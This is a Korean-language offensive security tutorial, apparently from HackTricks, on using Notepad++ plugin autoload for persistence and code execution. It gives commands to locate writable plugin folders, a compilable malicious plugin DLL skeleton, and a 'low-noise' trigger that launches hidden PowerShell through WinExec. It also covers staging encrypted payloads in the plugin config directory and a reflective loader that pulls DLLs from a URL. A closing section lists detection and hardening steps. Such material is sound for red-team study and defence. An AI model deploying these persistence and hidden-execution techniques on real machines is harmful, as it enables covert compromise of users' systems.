# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Notepad++ 플러그인 자동 로드 지속성 및 실행

{{#include ../../banners/hacktricks-training.md}}

Notepad++는 실행 시 **`plugins` 하위 폴더에서 발견되는 모든 플러그인 DLL을 자동으로 로드**합니다. 악성 플러그인을 **쓰기 가능한 Notepad++ 설치 경로**에 넣으면 편집기가 시작될 때마다 `notepad++.exe` 내부에서 코드가 실행됩니다. 이를 **지속성**, 은밀한 **최초 실행**에 악용하거나, 편집기를 관리자 권한으로 실행하는 경우 **프로세스 내 로더**로 사용할 수 있습니다.<sup>[[1]](#references)</sup>

**Notepad++ 7.6+** 부터 권장되는 수동 설치 구조는 **플러그인마다 하위 폴더 하나씩** 두는 것입니다 (`plugins\<PluginName>\<PluginName>.dll`). **포터블 모드** (`doLocalConf.xml` 파일이 `notepad++.exe`와 같은 디렉터리에 있으면)에서는 애플리케이션 트리 전체가 해당 디렉터리에 그대로 유지됩니다. 따라서 복사된 도구 번들이나 관리자 도구 번들이 사용자가 쓰기 가능한 손쉬운 실행 지점이 되는 경우가 많습니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>쓰기 가능한 플러그인 위치

- 표준 설치: `C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll` (일반적으로 쓰려면 관리자 권한이 필요합니다).<sup>[[1]](#references)</sup>
- 권한이 낮은 운영자가 사용할 수 있는 쓰기 가능 위치:<sup>[[1]](#references)</sup>
  - 사용자가 쓸 수 있는 폴더에서 **포터블 Notepad++ 빌드**를 사용합니다.
  - `C:\Program Files\Notepad++`를 사용자가 관리하는 경로(예: `%LOCALAPPDATA%\npp\`)에 복사한 뒤, 그 위치에서 `notepad++.exe`를 실행합니다.
  - 이미 `doLocalConf.xml`을 포함하고 있고 `Program Files` 외부에 있는 **관리자 도구 번들**, 압축을 푼 ZIP 사본 또는 헬프 데스크 도구 모음을 찾아봅니다.
- 각 플러그인은 `plugins` 아래의 자체 하위 폴더에 저장되며 시작 시 자동으로 로드됩니다. 메뉴 항목은 **플러그인** 아래에 표시됩니다.<sup>[[2]](#references)</sup>

빠른 1차 점검:

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>플러그인 로드 지점(실행 프리미티브)
Notepad++는 특정 **내보낸 함수**를 필요로 합니다. 초기화 중에 모두 호출되므로 여러 실행 지점이 생깁니다:<sup>[[1]](#references)</sup>
- **`DllMain`** — DLL이 로드될 때 즉시 실행됩니다(첫 번째 실행 지점).
- **`setInfo(NppData)`** — Notepad++ 핸들을 전달하기 위해 로드 시 한 번 호출됩니다. 일반적으로 메뉴 항목을 등록하는 곳입니다.
- **`getName()`** — 메뉴에 표시되는 플러그인 이름을 반환합니다.
- **`getFuncsArray(int *nbF)`** — 메뉴 명령을 반환합니다. 비어 있더라도 시작 시 호출됩니다.
- **`beNotified(SCNotification*)`** — Notepad++ / Scintilla 이벤트를 수신합니다(사용자 동작이나 편집기 이벤트가 발생할 때까지 페이로드 실행을 미루는 데 유용합니다).
- **`messageProc(UINT, WPARAM, LPARAM)`** — 메시지 처리기로, 대량의 데이터를 주고받을 때 유용합니다.
- **`isUnicode()`** — 로드 시 확인되는 호환성 플래그입니다.

대부분의 내보낸 함수는 **스텁**으로 구현할 수 있습니다. 자동 로드 중에는 `DllMain` 또는 위의 콜백 중 어느 곳에서든 실행할 수 있습니다.

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>최소 악성 플러그인 골격
예상되는 내보내기 함수를 포함한 DLL을 컴파일하고, 쓰기 가능한 Notepad++ 폴더의 `plugins\\MyNewPlugin\\MyNewPlugin.dll`에 배치합니다:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. DLL을 빌드합니다(Visual Studio/MinGW).
2. `plugins` 아래에 플러그인 하위 폴더를 만들고 DLL을 그 안에 넣습니다.
3. Notepad++를 다시 시작합니다. DLL이 자동으로 로드되어 `DllMain`과 후속 콜백을 실행합니다.

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>`beNotified`를 통한 저소음 트리거 패턴
OPSEC를 위해 많은 페이로드는 `DllMain`에서 실행되어서는 **안** 됩니다. 조금 더 은밀한 패턴은 플러그인이 문제없이 로드되도록 한 다음, **시작이 완료된 후**, **버퍼가 활성화된 후**, 또는 **첫 문자를 입력한 후**와 같은 실제 편집기 이벤트가 발생한 뒤에만 실행하는 것입니다.

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

이 방식은 눈에 띄는 `DllMain` 비콘보다 공개된 공격 연구 사례에 더 부합합니다. DLL은 여전히 시작 시 자동 로드되지만, Notepad++가 실제로 사용 중인 것처럼 보일 때까지 악성 동작이 지연됩니다.

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>플러그인 구성 디렉터리를 보조 저장소로 사용하기
Notepad++는 `NPPM_GETPLUGINSCONFIGDIR`을 제공하며, 이 함수는 **현재 사용자의 플러그인 구성 디렉터리**를 반환합니다.<sup>[[3]](#references)</sup> 악성 플러그인은 이를 이용해 디스크에 저장되는 DLL을 최소화하고 암호화된 구성 정보를 저장할 수 있습니다. 스테이징된 페이로드나 작업 지시 파일을 일반적인 플러그인 상태 데이터와 구분되지 않는 경로에 저장할 수도 있습니다.

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

운영상 다음과 같은 경우에 유용합니다:
- 자동 로드되는 작은 부트스트랩 DLL;
- 기본 플러그인 바이너리를 다시 건드리지 않고 사용자별 작업 지시를 처리;
- **자동 로드 트리거**를 더 무거운 2차 단계와 분리.

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>리플렉티브 로더 플러그인 패턴
무기화된 플러그인은 Notepad++를 **리플렉티브 DLL 로더**로 바꿀 수 있습니다:<sup>[[1]](#references)</sup>
- 최소한의 UI/메뉴 항목(예: "LoadDLL")을 표시합니다.
- 페이로드 DLL을 가져올 **파일 경로** 또는 **URL**을 입력받습니다.
- DLL을 현재 프로세스에 리플렉티브하게 매핑하고 내보낸 진입점(예: 가져온 DLL 내부의 로더 함수)을 호출합니다.
- 장점: 새 로더를 생성하는 대신 선량해 보이는 GUI 프로세스를 재사용합니다. 페이로드는 `notepad++.exe`의 무결성 수준을 이어받습니다(상승된 권한 컨텍스트 포함).
- 절충점: **서명되지 않은 플러그인 DLL**을 디스크에 기록하면 눈에 띕니다. 실용적인 변형으로는 자동 로드된 플러그인을 스텁으로만 사용하고 실제 임플란트는 다른 위치에 암호화해 스테이징하는 방법이 있습니다.

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>탐지 및 보안 강화 참고 사항
- Notepad++ 플러그인 디렉터리에 대한 **쓰기 작업을 차단하거나 모니터링**하세요(사용자 프로필의 포터블 사본 포함). 제어된 폴더 액세스 또는 애플리케이션 허용 목록을 사용 설정하세요.
- `plugins` 아래의 **새 서명되지 않은 DLL** , 포터블 Notepad++ 트리의 변경 사항, 그리고 `notepad++.exe`에서 발생하는 비정상적인 **자식 프로세스 및 네트워크 활동**에 경고를 설정하세요.
- 정상적인 플러그인을 기준선으로 삼고, 일반적인 Notepad++ 플러그인 인터페이스를 내보내는 동시에 셸, PowerShell 또는 네트워크 비콘을 실행하는 새 DLL이 있는지 조사하세요.
- 플러그인은 **Plugins Admin**을 통해서만 설치하도록 하고, 신뢰할 수 없는 경로에서 포터블 사본이 실행되지 않도록 제한하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [TrustedSec - Notepad++ 플러그인: 플러그와 페이로드](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Notepad++ 사용자 설명서 - 플러그인](https://npp-user-manual.org/docs/plugins/)
- [3] [Notepad++ 사용자 설명서 - 플러그인 통신](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
